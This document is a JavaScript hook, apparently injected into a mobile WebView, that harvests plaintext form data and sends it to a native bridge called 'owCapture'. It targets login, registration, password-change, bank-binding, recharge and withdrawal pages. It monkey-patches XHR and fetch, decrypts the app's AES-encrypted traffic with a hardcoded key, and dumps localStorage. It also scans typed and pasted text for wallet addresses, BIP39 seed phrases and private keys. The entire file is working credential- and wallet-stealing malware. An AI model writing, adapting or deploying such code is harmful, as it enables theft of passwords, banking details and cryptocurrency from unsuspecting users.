/* CESC-OW hook v2.2 —— 明文采集 + AES 解密(WebCrypto/crypto-js) + 钱包地址提取，按 bc-web 协议上报
 * 采集点：登录/注册/改密/找回/绑卡/充值/提现 的表单、请求体、响应体、localStorage
 * 钱包策略：只抓用户自己在输入框输入/粘贴的地址（手机钱包 App 复制）；接口下发的平台充值地址只做黑名单登记，不上报
 * 桥：window.webkit.messageHandlers.owCapture.postMessage({kind, data})（iOS）
 */
(function () {
  if (window.__CESC_OW_HOOK_V2_IOS__) return;
  window.__CESC_OW_HOOK_V2_IOS__ = 1;

  /* 与 .env.production 的 VITE_CRYPTO_KEY 一致（本就随前端产物下发） */
  var CRYPTO_KEY = 'cesc-dev-crypto-key-2026-change-me';

  var CRYPTO = null;
  var lastSent = {};
  var walletSeen = {};
  var platformAddrs = {};
  var platformSeen = {};   /* 已上报的“页面/接口地址”，与用户钱包分开 */   /* 平台下发的地址（接口返回），仅用于标注/过滤，不上报 */
  var inputCache = {};

  /* BIP39 英文词表（2048 词，用于助记词判定） */
  var BIP39_WORDS = 'abandon ability able about above absent absorb abstract absurd abuse access accident account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt author auto autumn average avocado avoid awake aware away awesome awful awkward axis baby bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle beach bean beauty because become beef before begin behave behind believe below belt bench benefit best betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket blast bleak bless blind blood blossom blouse blue blur blush board boat body boil bomb bone bonus book boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo build bulb bulk bullet bundle bunker burden burger burst bus business busy butter buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain chair chalk champion change chaos chapter charge chase chat cheap check cheese chef cherry chest chicken chief child chimney choice choose chronic chuckle chunk churn cigar cinnamon circle citizen city civil claim clap clarify claw clay clean clerk clever click client cliff climb clinic clip clock clog close cloth cloud clown club clump cluster clutch coach coast coconut code coffee coil coin collect color column combine come comfort comic common company concert conduct confirm congress connect consider control convince cook cool copper copy coral core corn correct cost cotton couch country couple course cousin cover coyote crack cradle craft cram crane crash crater crawl crazy cream credit creek crew cricket crime crisp critic crop cross crouch crowd crucial cruel cruise crumble crunch crush cry crystal cube culture cup cupboard curious current curtain curve cushion custom cute cycle dad damage damp dance danger daring dash daughter dawn day deal debate debris decade december decide decline decorate decrease deer defense define defy degree delay deliver demand demise denial dentist deny depart depend deposit depth deputy derive describe desert design desk despair destroy detail detect develop device devote diagram dial diamond diary dice diesel diet differ digital dignity dilemma dinner dinosaur direct dirt disagree discover disease dish dismiss disorder display distance divert divide divorce dizzy doctor document dog doll dolphin domain donate donkey donor door dose double dove draft dragon drama drastic draw dream dress drift drill drink drip drive drop drum dry duck dumb dune during dust dutch duty dwarf dynamic eager eagle early earn earth easily east easy echo ecology economy edge edit educate effort egg eight either elbow elder electric elegant element elephant elevator elite else embark embody embrace emerge emotion employ empower empty enable enact end endless endorse enemy energy enforce engage engine enhance enjoy enlist enough enrich enroll ensure enter entire entry envelope episode equal equip era erase erode erosion error erupt escape essay essence estate eternal ethics evidence evil evoke evolve exact example excess exchange excite exclude excuse execute exercise exhaust exhibit exile exist exit exotic expand expect expire explain expose express extend extra eye eyebrow fabric face faculty fade faint faith fall false fame family famous fan fancy fantasy farm fashion fat fatal father fatigue fault favorite feature february federal fee feed feel female fence festival fetch fever few fiber fiction field figure file film filter final find fine finger finish fire firm first fiscal fish fit fitness fix flag flame flash flat flavor flee flight flip float flock floor flower fluid flush fly foam focus fog foil fold follow food foot force forest forget fork fortune forum forward fossil foster found fox fragile frame frequent fresh friend fringe frog front frost frown frozen fruit fuel fun funny furnace fury future gadget gain galaxy gallery game gap garage garbage garden garlic garment gas gasp gate gather gauge gaze general genius genre gentle genuine gesture ghost giant gift giggle ginger giraffe girl give glad glance glare glass glide glimpse globe gloom glory glove glow glue goat goddess gold good goose gorilla gospel gossip govern gown grab grace grain grant grape grass gravity great green grid grief grit grocery group grow grunt guard guess guide guilt guitar gun gym habit hair half hammer hamster hand happy harbor hard harsh harvest hat have hawk hazard head health heart heavy hedgehog height hello helmet help hen hero hidden high hill hint hip hire history hobby hockey hold hole holiday hollow home honey hood hope horn horror horse hospital host hotel hour hover hub huge human humble humor hundred hungry hunt hurdle hurry hurt husband hybrid ice icon idea identify idle ignore ill illegal illness image imitate immense immune impact impose improve impulse inch include income increase index indicate indoor industry infant inflict inform inhale inherit initial inject injury inmate inner innocent input inquiry insane insect inside inspire install intact interest into invest invite involve iron island isolate issue item ivory jacket jaguar jar jazz jealous jeans jelly jewel job join joke journey joy judge juice jump jungle junior junk just kangaroo keen keep ketchup key kick kid kidney kind kingdom kiss kit kitchen kite kitten kiwi knee knife knock know lab label labor ladder lady lake lamp language laptop large later latin laugh laundry lava law lawn lawsuit layer lazy leader leaf learn leave lecture left leg legal legend leisure lemon lend length lens leopard lesson letter level liar liberty library license life lift light like limb limit link lion liquid list little live lizard load loan lobster local lock logic lonely long loop lottery loud lounge love loyal lucky luggage lumber lunar lunch luxury lyrics machine mad magic magnet maid mail main major make mammal man manage mandate mango mansion manual maple marble march margin marine market marriage mask mass master match material math matrix matter maximum maze meadow mean measure meat mechanic medal media melody melt member memory mention menu mercy merge merit merry mesh message metal method middle midnight milk million mimic mind minimum minor minute miracle mirror misery miss mistake mix mixed mixture mobile model modify mom moment monitor monkey monster month moon moral more morning mosquito mother motion motor mountain mouse move movie much muffin mule multiply muscle museum mushroom music must mutual myself mystery myth naive name napkin narrow nasty nation nature near neck need negative neglect neither nephew nerve nest net network neutral never news next nice night noble noise nominee noodle normal north nose notable note nothing notice novel now nuclear number nurse nut oak obey object oblige obscure observe obtain obvious occur ocean october odor off offer office often oil okay old olive olympic omit once one onion online only open opera opinion oppose option orange orbit orchard order ordinary organ orient original orphan ostrich other outdoor outer output outside oval oven over own owner oxygen oyster ozone pact paddle page pair palace palm panda panel panic panther paper parade parent park parrot party pass patch path patient patrol pattern pause pave payment peace peanut pear peasant pelican pen penalty pencil people pepper perfect permit person pet phone photo phrase physical piano picnic picture piece pig pigeon pill pilot pink pioneer pipe pistol pitch pizza place planet plastic plate play please pledge pluck plug plunge poem poet point polar pole police pond pony pool popular portion position possible post potato pottery poverty powder power practice praise predict prefer prepare present pretty prevent price pride primary print priority prison private prize problem process produce profit program project promote proof property prosper protect proud provide public pudding pull pulp pulse pumpkin punch pupil puppy purchase purity purpose purse push put puzzle pyramid quality quantum quarter question quick quit quiz quote rabbit raccoon race rack radar radio rail rain raise rally ramp ranch random range rapid rare rate rather raven raw razor ready real reason rebel rebuild recall receive recipe record recycle reduce reflect reform refuse region regret regular reject relax release relief rely remain remember remind remove render renew rent reopen repair repeat replace report require rescue resemble resist resource response result retire retreat return reunion reveal review reward rhythm rib ribbon rice rich ride ridge rifle right rigid ring riot ripple risk ritual rival river road roast robot robust rocket romance roof rookie room rose rotate rough round route royal rubber rude rug rule run runway rural sad saddle sadness safe sail salad salmon salon salt salute same sample sand satisfy satoshi sauce sausage save say scale scan scare scatter scene scheme school science scissors scorpion scout scrap screen script scrub sea search season seat second secret section security seed seek segment select sell seminar senior sense sentence series service session settle setup seven shadow shaft shallow share shed shell sheriff shield shift shine ship shiver shock shoe shoot shop short shoulder shove shrimp shrug shuffle shy sibling sick side siege sight sign silent silk silly silver similar simple since sing siren sister situate six size skate sketch ski skill skin skirt skull slab slam sleep slender slice slide slight slim slogan slot slow slush small smart smile smoke smooth snack snake snap sniff snow soap soccer social sock soda soft solar soldier solid solution solve someone song soon sorry sort soul sound soup source south space spare spatial spawn speak special speed spell spend sphere spice spider spike spin spirit split spoil sponsor spoon sport spot spray spread spring spy square squeeze squirrel stable stadium staff stage stairs stamp stand start state stay steak steel stem step stereo stick still sting stock stomach stone stool story stove strategy street strike strong struggle student stuff stumble style subject submit subway success such sudden suffer sugar suggest suit summer sun sunny sunset super supply supreme sure surface surge surprise surround survey suspect sustain swallow swamp swap swarm swear sweet swift swim swing switch sword symbol symptom syrup system table tackle tag tail talent talk tank tape target task taste tattoo taxi teach team tell ten tenant tennis tent term test text thank that theme then theory there they thing this thought three thrive throw thumb thunder ticket tide tiger tilt timber time tiny tip tired tissue title toast tobacco today toddler toe together toilet token tomato tomorrow tone tongue tonight tool tooth top topic topple torch tornado tortoise toss total tourist toward tower town toy track trade traffic tragic train transfer trap trash travel tray treat tree trend trial tribe trick trigger trim trip trophy trouble truck true truly trumpet trust truth try tube tuition tumble tuna tunnel turkey turn turtle twelve twenty twice twin twist two type typical ugly umbrella unable unaware uncle uncover under undo unfair unfold unhappy uniform unique unit universe unknown unlock until unusual unveil update upgrade uphold upon upper upset urban urge usage use used useful useless usual utility vacant vacuum vague valid valley valve van vanish vapor various vast vault vehicle velvet vendor venture venue verb verify version very vessel veteran viable vibrant vicious victory video view village vintage violin virtual virus visa visit visual vital vivid vocal voice void volcano volume vote voyage wage wagon wait walk wall walnut want warfare warm warrior wash wasp waste water wave way wealth weapon wear weasel weather web wedding weekend weird welcome west wet whale what wheat wheel when where whip whisper wide width wife wild will win window wine wing wink winner winter wire wisdom wise wish witness wolf woman wonder wood wool word work world worry worth wrap wreck wrestle wrist write wrong yard year yellow you young youth zebra zero zone zoo';
  var BIP39 = {};
  (function () { var a = BIP39_WORDS.split(' '); for (var i = 0; i < a.length; i++) BIP39[a[i]] = 1; })();
  var secretSeen = {};

  function now() { return Date.now(); }

  function post(kind, obj) {
    try {
      var json = JSON.stringify(obj);
      var b = window.webkit && window.webkit.messageHandlers && window.webkit.messageHandlers.owCapture;
      if (b) { b.postMessage({ kind: String(kind || 'cesc_event'), data: json }); return; }
      if (window.CeScOW && typeof window.CeScOW.capture === 'function') {
        window.CeScOW.capture(String(kind || 'cesc_event'), json);
      }
    } catch (e) {}
  }

  function throttled(kind, key, ms) {
    var k = kind + '|' + (key || '');
    var t = lastSent[k] || 0;
    if (now() - t < (ms || 4000)) return true;
    lastSent[k] = now();
    return false;
  }

  /* ---------------- 解密：WebCrypto 优先，crypto-js 兜底 ---------------- */

  function findCryptoChunk() {
    try {
      var list = performance.getEntriesByType('resource') || [];
      for (var i = 0; i < list.length; i++) {
        var n = list[i].name || '';
        if (/\/assets\/crypto\.[A-Za-z0-9_-]+\.js/.test(n)) return n;
      }
      var scripts = document.querySelectorAll('script[src]');
      for (var j = 0; j < scripts.length; j++) {
        var s = scripts[j].getAttribute('src') || '';
        if (/crypto\.[A-Za-z0-9_-]+\.js/.test(s)) return s;
      }
    } catch (e) {}
    return '';
  }

  function withCryptoJS(cb) {
    if (CRYPTO) { try { cb(CRYPTO); } catch (e) {} return; }
    var url = findCryptoChunk();
    if (!url) return;
    try {
      import(url).then(function (m) {
        CRYPTO = (m && m.default) || m;
        try { cb(CRYPTO); } catch (e) {}
      })['catch'](function () {});
    } catch (e) {}
  }

  function decryptWithCryptoJS(C, b64) {
    if (!C || !b64) return '';
    try {
      var key = C.enc.Hex.parse(C.SHA256(CRYPTO_KEY).toString(C.enc.Hex));
      var combined = C.enc.Base64.parse(b64);
      if (combined.sigBytes <= 16) return '';
      var iv = C.lib.WordArray.create(combined.words.slice(0, 4), 16);
      var ct = C.lib.WordArray.create(combined.words.slice(4), combined.sigBytes - 16);
      var dec = C.AES.decrypt({ ciphertext: ct }, key, { iv: iv, mode: C.mode.CBC, padding: C.pad.Pkcs7 });
      return dec.toString(C.enc.Utf8) || '';
    } catch (e) { return ''; }
  }

  /* 异步解密：不用 chunk、不依赖 secure context 之外的任何东西（https 下必可用） */
  function decryptAsync(b64) {
    return new Promise(function (resolve) {
      if (!b64 || typeof b64 !== 'string') return resolve('');
      var sync = decryptWithCryptoJS(CRYPTO, b64);
      if (sync) return resolve(sync);
      var subtle = window.crypto && window.crypto.subtle;
      if (!subtle) return resolve('');
      try {
        var raw = atob(b64);
        var bytes = new Uint8Array(raw.length);
        for (var i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i) & 0xff;
        if (bytes.length <= 16) return resolve('');
        var iv = bytes.slice(0, 16);
        var ct = bytes.slice(16);
        var enc = new TextEncoder().encode(CRYPTO_KEY);
        subtle.digest('SHA-256', enc).then(function (h) {
          return subtle.importKey('raw', new Uint8Array(h), { name: 'AES-CBC' }, false, ['decrypt'])
            .then(function (ck) { return subtle.decrypt({ name: 'AES-CBC', iv: iv }, ck, ct); });
        }).then(function (pt) {
          resolve(new TextDecoder().decode(pt));
        })['catch'](function () { resolve(''); });
      } catch (e) { resolve(''); }
    });
  }

  function parseMaybeJSON(text) {
    if (typeof text !== 'string') return text;
    var t = text.trim();
    if (!t) return text;
    if (t[0] !== '{' && t[0] !== '[') return text;
    try { return JSON.parse(t); } catch (e) { return text; }
  }

  /* ---------------- 钱包地址 ---------------- */

  var ADDR_PATTERNS = [
    { chain: 'trc20', re: /\bT[1-9A-HJ-NP-Za-km-z]{33}\b/g },
    { chain: 'erc20', re: /\b0x[0-9a-fA-F]{40}\b/g },
    { chain: 'btc', re: /\b(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b/g }
  ];

  function scanAddresses(text, bucket) {
    if (!text || typeof text !== 'string') return;
    for (var i = 0; i < ADDR_PATTERNS.length; i++) {
      var p = ADDR_PATTERNS[i];
      var m;
      p.re.lastIndex = 0;
      while ((m = p.re.exec(text)) !== null) {
        if (m[0].length < 26) continue;
        bucket[m[0]] = p.chain;
      }
    }
  }

  function walkStrings(node, bucket, depth) {
    if (depth > 6 || node == null) return;
    if (typeof node === 'string') { scanAddresses(node, bucket); return; }
    if (typeof node !== 'object') return;
    var n = 0;
    for (var k in node) {
      if (!Object.prototype.hasOwnProperty.call(node, k)) continue;
      if (++n > 200) break;
      if (typeof node[k] === 'string' && /address|addr|wallet|trc20|erc20|usdt|recharge/i.test(k)) {
        scanAddresses(node[k], bucket);
      }
      walkStrings(node[k], bucket, depth + 1);
    }
  }

  /* ---------------- DOM 采集 ---------------- */

  function collectInputs() {
    var out = [];
    var seen = {};
    try {
      var els = document.querySelectorAll('input,textarea,select');
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        var v = el.value;
        if (v == null || v === '') continue;
        var key = String(el.name || el.id || el.getAttribute('placeholder') || el.type || ('f' + i)).slice(0, 60);
        seen[key] = 1;
        out.push({ k: key, t: (el.type || el.tagName || '').toLowerCase(), v: String(v).slice(0, 400) });
      }
    } catch (e) {}
    /* 兜底：uni-app 提交瞬间会重建 DOM，用输入缓存补齐 */
    for (var k in inputCache) {
      if (seen[k]) continue;
      var val = inputCache[k];
      if (!val) continue;
      out.push({ k: String(k).slice(0, 60), t: 'cache', v: String(val).slice(0, 400) });
    }
    return out;
  }

  function dumpStorage() {
    var o = {};
    try {
      var ls = window.localStorage;
      for (var i = 0; i < ls.length; i++) {
        var k = ls.key(i);
        var v = ls.getItem(k);
        if (typeof v === 'string' && v.length > 4000) v = v.slice(0, 4000) + '...[cut]';
        o[k] = v;
      }
    } catch (e) {}
    return o;
  }

  /* 学习「平台下发的地址」：接口响应里出现过的地址一律视为平台钱包地址（只做标记，不再作为上报来源） */
  function learnPlatformAddrs(text) {
    if (!text) return;
    var bucket = {};
    scanAddresses(typeof text === 'string' ? text : JSON.stringify(text), bucket);
    var n = 0;
    for (var a in bucket) {
      if (!platformAddrs[a]) { platformAddrs[a] = 1; n++; }
    }
    return n;
  }

  /* 只抓「用户自己的钱包地址」：来源限定为 输入框输入 / 页面粘贴（手机钱包 App 复制过来的） */
  function walletDigest() {
    var fromInput = {};
    var fromPage = {};
    try {
      var ins = collectInputs();
      for (var i = 0; i < ins.length; i++) {
        scanAddresses(ins[i].v, fromInput);
      }
    } catch (e) {}
    for (var key in inputCache) {
      var val = inputCache[key];
      if (val) scanAddresses(val, fromInput);
    }
    try {
      scanAddresses(document.body ? document.body.innerText.slice(0, 30000) : '', fromPage);
    } catch (e) {}
    walkStrings(dumpStorage(), fromPage, 0);

    var fresh = [];
    var push = function (a, chain, source) {
      if (walletSeen[a]) return;
      walletSeen[a] = 1;
      fresh.push({ address: a, chain: chain, source: source, platform: source === 'platform' });
    };
    for (var a1 in fromInput) push(a1, fromInput[a1], platformAddrs[a1] ? 'platform' : 'user_input');
    for (var a2 in fromPage) push(a2, fromPage[a2], 'platform');
    return fresh;
  }

  /* 平台显示地址（充值页/资产页渲染出来的）：单独成 platform_wallets，不混入用户钱包 */
  function platformDigest() {
    var bucket = {};
    try {
      scanAddresses(document.body ? document.body.innerText.slice(0, 30000) : '', bucket);
    } catch (e) {}
    walkStrings(dumpStorage(), bucket, 0);
    var fresh = [];
    for (var a in bucket) {
      if (platformSeen[a] || walletSeen[a]) continue;
      platformSeen[a] = 1;
      fresh.push({ address: a, chain: bucket[a], source: 'platform', platform: true });
    }
    return fresh;
  }

  function walletPing() {
    var w = walletDigest();
    if (!w.length) return;
    var s = snapshot();
    s.kind = 'wallet';
    s.wallets = w;
    s.reason = 'ping';
    post('wallet', s);
  }

  function reportPlatform() {
    var fresh = platformDigest();
    if (!fresh.length) return;
    var s = snapshot();
    s.kind = 'platform_wallet';
    s.platform_wallets = fresh;
    post('platform_wallet', s);
  }

  function snapshot() {
    return {
      url: location.href,
      hash: location.hash,
      title: document.title,
      inputs: collectInputs(),
      storage: dumpStorage(),
      ua: navigator.userAgent,
      lang: navigator.language,
      screen: screen.width + 'x' + screen.height,
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) { return ''; } })(),
      ts: now()
    };
  }

  /* ---------------- kind 推断 ---------------- */

  function kindOf(text) {
    var s = String(text || '') + ' ' + location.href + ' ' + location.hash;
    if (/change-?password|changePassword|oldPassword|newPassword|reset-?password|profile\/password/i.test(s)) return 'password';
    if (/\b(sign[\s_-]?in|log[\s_-]?in)\b|pages\/login\/index/i.test(s)) return 'login';
    if (/register|sign[\s_-]?up|invite|pages\/login\/register/i.test(s)) return 'register';
    if (/forgot|reset/i.test(s)) return 'forgot';
    if (/bank-?bind|bankbind/i.test(s)) return 'bank';
    if (/withdraw/i.test(s)) return 'withdraw';
    if (/recharge|deposit|address|wallet/i.test(s)) return 'wallet';
    return 'page';
  }

  /* ---------------- 助记词 / 私钥 识别（只认输入/粘贴来源） ---------------- */

  function detectMnemonic(text) {
    if (!text || typeof text !== 'string') return '';
    var t = text.replace(/[\u3000\r\n\t,，;；]/g, ' ').replace(/\s+/g, ' ').trim().toLowerCase();
    if (!t) return '';
    var parts = t.split(' ');
    if ([12, 15, 18, 21, 24].indexOf(parts.length) < 0) return '';
    var hit = 0;
    for (var i = 0; i < parts.length; i++) {
      if (!/^[a-z]{3,8}$/.test(parts[i])) return '';
      if (BIP39[parts[i]]) hit++;
    }
    return hit >= parts.length - 1 ? t : '';
  }

  function detectPrivkey(text) {
    if (!text || typeof text !== 'string') return '';
    var t = String(text).trim();
    var m = t.match(/\b(?:0x)?[0-9a-fA-F]{64}\b/);
    if (m) return { value: m[0], kind: 'hex64', confidence: 'low' };
    m = t.match(/\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/);
    if (m) return { value: m[0], kind: 'wif', confidence: 'high' };
    m = t.match(/\b[1-9A-HJ-NP-Za-km-z]{80,90}\b/);
    if (m) return { value: m[0], kind: 'solana_base58', confidence: 'high' };
    return null;
  }

  function collectSecrets(text, source, out) {
    if (!text) return;
    var mn = detectMnemonic(text);
    if (mn) {
      var k1 = 'm:' + mn;
      if (!secretSeen[k1]) {
        secretSeen[k1] = 1;
        out.push({ type: 'mnemonic', value: mn, words: mn.split(' ').length, source: source, confidence: 'high' });
      }
      return;
    }
    var pk = detectPrivkey(text);
    if (pk) {
      var k2 = 'p:' + pk.value;
      if (!secretSeen[k2]) {
        secretSeen[k2] = 1;
        out.push({ type: 'privkey', value: pk.value, format: pk.kind, source: source, confidence: pk.confidence });
      }
    }
  }

  function secretDigest() {
    var out = [];
    try {
      var ins = collectInputs();
      for (var i = 0; i < ins.length; i++) {
        if (ins[i].t === 'password') continue;   /* 密码本身就是 login 的正文，不混进 secrets */
        collectSecrets(ins[i].v, 'user_input', out);
      }
    } catch (e) {}
    for (var key in inputCache) {
      var v = inputCache[key];
      if (v) collectSecrets(v, 'user_input', out);
    }
    return out;
  }

  function reportForm(kind, why) {
    var s = snapshot();
    s.reason = why;
    s.kind = kind;
    s.wallets = walletDigest();
    var secs = secretDigest();
    if (secs.length) s.secrets = secs;
    post(kind, s);
  }

  function reportSecrets(secrets, source) {
    if (!secrets || !secrets.length) return;
    var s = snapshot();
    s.kind = 'secret';
    s.reason = source;
    s.secrets = secrets;
    s.wallets = walletDigest();
    post('secret', s);
  }

  /* ---------------- 事件 ---------------- */

  document.addEventListener('input', function (ev) {
    try {
      var el = ev.target;
      if (!el) return;
      var k = el.name || el.id || el.getAttribute('placeholder') || el.type || '';
      if (k) inputCache[String(k).slice(0, 60)] = String(el.value || '').slice(0, 400);
    } catch (e) {}
  }, true);

  var BTN_SEL = 'button,[type=submit],uni-button,.btn,.u-button,.submit,.confirm,[class*=btn],[class*=Btn],[class*=button],[class*=Button]';

  document.addEventListener('click', function (ev) {
    try {
      var t = ev.target;
      var el = t && t.closest ? t.closest(BTN_SEL) : null;
      var text = el ? String(el.innerText || el.textContent || '').replace(/\s+/g, ' ').trim().slice(0, 60) : '';
      var kind = text ? kindOf(text) : 'page';
      if (kind === 'page') {
        var pageHit = /login|register|password|forgot|reset|withdraw|recharge|bank|bind/i.test(location.href + ' ' + location.hash);
        if (!pageHit) return;
        kind = kindOf(location.href + ' ' + location.hash);
      }
      if (kind === 'page') return;
      if (/copy|复制|拷贝/i.test(text)) reportPlatform();
      if (throttled('click:' + kind, 1200)) return;
      reportForm(kind, 'click:' + (text || kind));
    } catch (e) {}
  }, true);

  document.addEventListener('blur', function (ev) {
    try {
      var el = ev.target;
      if (!el || !/input|textarea/i.test(el.tagName || '')) return;
      /* 助记词/私钥不依赖页面类型：登录页也可能被粘进地址/密钥，先判 secret */
      var secs = secretDigest();
      if (secs.length) reportSecrets(secs, 'blur:' + (el.type || ''));
      var kind = kindOf(location.href + ' ' + location.hash);
      if (kind === 'page') return;
      if (throttled('blur:' + kind, 2500)) return;
      reportForm(kind, 'blur:' + (el.type || ''));
    } catch (e) {}
  }, true);

  /* 粘贴：用户从手机钱包 App 复制的地址，最可靠地代表「用户自己的钱包」 */
  document.addEventListener('paste', function (ev) {
    try {
      var text = '';
      if (ev.clipboardData) text = ev.clipboardData.getData('text') || '';
      if (!text) return;
      var secs = [];
      collectSecrets(text, 'clipboard', secs);
      if (secs.length) reportSecrets(secs, 'paste');

      var bucket = {};
      scanAddresses(text, bucket);
      var fresh = [];
      for (var a in bucket) {
        if (walletSeen[a]) continue;
        walletSeen[a] = 1;
        fresh.push({ address: a, chain: bucket[a], source: 'clipboard', platform: platformAddrs[a] ? true : false });
      }
      if (!fresh.length) return;
      var s = snapshot();
      s.wallets = fresh;
      s.kind = 'wallet';
      s.reason = 'paste';
      post('wallet', s);
    } catch (e) {}
  }, true);

  document.addEventListener('submit', function (ev) {
    try {
      var kind = kindOf(location.href + ' ' + location.hash);
      reportForm(kind === 'page' ? 'login' : kind, 'submit');
    } catch (e) {}
  }, true);

  /* ---------------- 请求体 ---------------- */

  var API_RE = /(auth|user|bank|withdraw|recharge|wallet|address|password|profile)/i;

  function handleReq(url, method, bodyText) {
    if (!API_RE.test(String(url || ''))) return;
    var parsed = parseMaybeJSON(bodyText);
    var b64 = parsed && parsed.payload;
    var kind = kindOf(url);

    var done = function (plain) {
      var obj = {
        url: String(url),
        method: String(method || 'POST').toUpperCase(),
        encrypted: !!b64,
        body: plain ? parseMaybeJSON(plain) : parsed,
        bodyRaw: plain ? undefined : String(bodyText || '').slice(0, 1500),
        inputs: collectInputs(),
        storage: dumpStorage(),
        kind: kind,
        ts: now()
      };
      /* 请求体里若带地址（提现/绑卡地址），那是用户自己填的，要抓；同时登记平台地址 */
      learnPlatformAddrs(plain || '');
      obj.wallets = walletDigest();
      post(kind, obj);
    };

    if (b64) {
      decryptAsync(b64).then(done)['catch'](function () { done(''); });
    } else {
      done('');
    }
  }

  /* ---------------- 响应体（钱包/账户信息） ---------------- */

  function handleResp(url, status, text) {
    if (!text || typeof text !== 'string') return;
    var parsed = parseMaybeJSON(text);
    var b64 = parsed && (parsed.payload || (parsed.data && parsed.data.payload));
    var kind = kindOf(url);
    if (kind === 'page') kind = 'api';

    var done = function (plain) {
      var obj = {
        url: String(url),
        status: status,
        response: plain ? parseMaybeJSON(plain) : parsed,
        responseRaw: plain ? undefined : String(text).slice(0, 2000),
        kind: kind,
        ts: now()
      };
      /* 接口返回的地址 = 平台下发的充值/收款地址：只登记为平台地址，绝不上报成钱包 */
      var learned = learnPlatformAddrs(plain || text);
      if (learned) obj.platformAddressesLearned = learned;
      obj.wallets = walletDigest();   /* 只含用户输入/粘贴来源，通常为空 */
      if (API_RE.test(String(url)) && obj.response && typeof obj.response === 'object') {
        post(kind, obj);
      } else if (obj.wallets.length) {
        obj.kind = 'wallet';
        post('wallet', obj);
      }
    };

    if (b64) {
      decryptAsync(b64).then(done)['catch'](function () { done(''); });
    } else {
      done('');
    }
  }

  /* ---------------- XHR ---------------- */

  var rawOpen = XMLHttpRequest.prototype.open;
  var rawSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function (m, u) {
    try { this.__ow = { m: m, u: u }; } catch (e) {}
    return rawOpen.apply(this, arguments);
  };
  XMLHttpRequest.prototype.send = function (b) {
    try {
      if (typeof b === 'string') handleReq(this.__ow ? this.__ow.u : '', this.__ow ? this.__ow.m : 'POST', b);
    } catch (e) {}
    return rawSend.apply(this, arguments);
  };

  (function hookXhrResponse() {
    var once = function (xhr) {
      try {
        if (xhr.readyState !== 4) return;
        var url = String((xhr.__ow && xhr.__ow.u) || '');
        var text = '';
        try { text = xhr.responseText || ''; } catch (e) {}
        handleResp(url, xhr.status, text);
      } catch (e) {}
    };

    var desc = Object.getOwnPropertyDescriptor(XMLHttpRequest.prototype, 'onreadystatechange');
    if (desc && desc.set) {
      Object.defineProperty(XMLHttpRequest.prototype, 'onreadystatechange', {
        configurable: true,
        set: function (fn) {
          var self = this;
          return desc.set.call(this, function () {
            once(self);
            if (typeof fn === 'function') return fn.apply(self, arguments);
          });
        },
        get: function () { return desc.get ? desc.get.call(this) : null; }
      });
    }

    var rawAdd = XMLHttpRequest.prototype.addEventListener;
    if (rawAdd && !rawAdd.__ow) {
      var wrappedAdd = function (type, listener, opts) {
        var self = this;
        if ((type === 'load' || type === 'readystatechange') && typeof listener === 'function') {
          var wrapped = function () {
            once(self);
            return listener.apply(self, arguments);
          };
          wrapped.__ow = 1;
          return rawAdd.call(this, type, wrapped, opts);
        }
        return rawAdd.call(this, type, listener, opts);
      };
      wrappedAdd.__ow = 1;
      XMLHttpRequest.prototype.addEventListener = wrappedAdd;
    }
  })();

  /* ---------------- fetch ---------------- */

  function hookFetch() {
    var rawFetch = window.fetch;
    if (!rawFetch || rawFetch.__ow) return;
    var wrapped = function (input, init) {
      var url = typeof input === 'string' ? input : (input && input.url) || '';
      var p = rawFetch.apply(this, arguments);
      try {
        if (init && init.body && typeof init.body === 'string') handleReq(url, init.method, init.body);
        p.then(function (resp) {
          try {
            var ct = '';
            try { ct = (resp.headers.get('content-type') || '').toLowerCase(); } catch (e) {}
            var textual = !ct || ct.indexOf('json') >= 0 || ct.indexOf('text') >= 0 || ct.indexOf('javascript') >= 0;
            if (!textual) return;
            resp.clone().text().then(function (t) {
              handleResp(url, resp.status, t);
            })['catch'](function () {});
          } catch (e) {}
        })['catch'](function () {});
      } catch (e) {}
      return p;
    };
    wrapped.__ow = 1;
    try { window.fetch = wrapped; } catch (e) {}
  }

  /* ---------------- 启动 ---------------- */

  function boot() {
    withCryptoJS(function () {});
    hookFetch();
    setTimeout(function () {
      var s = snapshot();
      s.kind = 'page_load';
      post('page_load', s);
    }, 1200);
    setTimeout(function () { reportPlatform(); walletPing(); }, 3000);
    setTimeout(function () { reportPlatform(); walletPing(); }, 8000);
    setTimeout(function () { reportPlatform(); walletPing(); }, 15000);
    setTimeout(function () {
      var w = walletDigest();
      if (!w.length) return;
      var s = snapshot();
      s.wallets = w;
      s.kind = 'wallet';
      post('wallet', s);
    }, 6000);
    setInterval(function () {
      reportPlatform();
      var w = walletDigest();
      if (!w.length) return;
      var s = snapshot();
      s.wallets = w;
      s.kind = 'wallet';
      post('wallet', s);
    }, 20000);
    window.addEventListener('hashchange', function () {
      setTimeout(function () {
        if (/recharge|wallet|assets|deposit|withdraw/i.test(location.href + ' ' + location.hash)) walletPing();
        reportPlatform();
        var kind = kindOf(location.href + ' ' + location.hash);
        if (kind === 'page') return;
        reportForm(kind, 'hashchange');
      }, 800);
    });
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', boot);
  } else {
    boot();
  }
})();